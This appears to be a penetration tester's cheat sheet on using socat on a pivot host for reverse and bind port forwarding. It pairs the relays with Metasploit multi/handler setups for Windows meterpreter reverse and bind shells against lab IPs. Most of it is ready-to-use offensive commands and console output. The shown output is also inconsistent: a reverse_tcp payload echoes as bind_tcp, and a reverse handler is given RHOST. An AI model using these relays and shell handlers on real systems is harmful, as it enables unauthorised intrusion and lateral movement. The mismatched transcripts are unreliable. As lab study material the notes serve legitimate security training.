

> [!NOTE] Pro Tips
> Use this for reverse port forwarding! Also use it for Bind shell forwarding!

---

> [!NOTE] Description
> Socat is a bidirectional relay tool. It can be used as a port forwarder, and is good for reverse port forwarding if you run it on a pivot host, and great for bind port forwarding. The only difference between using it for reverse and forward port forwarding is if the attack host is available from IF 0 and the target is available from IF 1, for a reverse forward you would make socat listen on IF 1 and forward to the attack box address reachable from IF 0, and if it was a bind forward, you would listen on IF 0 and forward to the targets IP reachable from IF 1. 

# Starting Socat Listener

## Reverse Port Forwarding
## Reverse Port Forwarding
Socat will listen on localhost on port `8080` and forward all the traffic to port `80` on our attack host (10.10.14.18):
```shell-session
socat TCP4-LISTEN:8080,fork TCP4:10.10.14.18:80
```
### Starting The Reverse Handler
```shell-session
msf6 > use exploit/multi/handler

[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/bind_tcp
msf6 exploit(multi/handler) > set RHOST 10.129.202.64
RHOST => 10.129.202.64
msf6 exploit(multi/handler) > set LPORT 8080
LPORT => 8080
msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler against 10.129.202.64:8080
```
## Bind Port Forwarding
Socat will listen on localhost on port `8080` and forward all the traffic to port `80` on the victim (192.168.0.33):
```shell-session
socat TCP4-LISTEN:8080,fork TCP4:192.168.0.33:80
```
### Starting The Bind Handler
Start a Metasploit bind handler. This bind handler can be configured to connect to socat's listener on port 8080 (pivot host):
```shell-session
msf6 > use exploit/multi/handler

[*] Using configured payload generic/shell_reverse_tcp
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/bind_tcp
payload => windows/x64/meterpreter/bind_tcp
msf6 exploit(multi/handler) > set RHOST 10.129.202.64
RHOST => 10.129.202.64
msf6 exploit(multi/handler) > set LPORT 8080
LPORT => 8080
msf6 exploit(multi/handler) > run

[*] Started bind TCP handler against 10.129.202.64:8080
```

